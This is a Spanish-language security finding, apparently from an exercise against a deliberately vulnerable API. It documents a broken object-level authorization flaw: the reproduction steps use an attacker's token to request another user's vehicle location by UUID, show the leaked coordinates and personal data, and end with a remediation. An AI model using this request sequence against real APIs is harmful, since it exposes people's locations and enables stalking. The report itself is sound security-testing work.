# API1 - Broken Object Level Authorization (BOLA)

## Descripción
La API no verifica si el usuario autenticado es el propietario
del recurso solicitado. Cualquier usuario puede acceder a la
ubicación y datos personales del vehículo de otro usuario
conociendo únicamente su UUID.

## Severidad
🔴 CRÍTICA

## Pasos para reproducir

### 1. Obtener token del atacante
POST /identity/api/auth/login
email: test@test.com

### 2. Obtener UUID del vehículo víctima
(por enumeración o ingeniería social)
UUID: bd457a04-d39a-4b21-a51a-b767fe8198bc

### 3. Acceder al vehículo de la víctima con token del atacante
GET /identity/api/v2/vehicle/bd457a04-d39a-4b21-a51a-b767fe8198bc/location
Authorization: Bearer <token_atacante>

## Respuesta obtenida (evidencia)
{
  "carId": "bd457a04-d39a-4b21-a51a-b767fe8198bc",
  "vehicleLocation": {
    "id": 4,
    "latitude": "38.206348",
    "longitude": "-84.270172"
  },
  "fullName": "Victim User",
  "email": "victim@test.com"
}

## Impacto
- Exposición de ubicación en tiempo real de cualquier vehículo
- Exposición de datos personales (nombre, email) de cualquier usuario
- Permite stalking o seguimiento de usuarios

## Remediación
Verificar en cada petición que el UUID del vehículo solicitado
pertenece al usuario autenticado en el token JWT.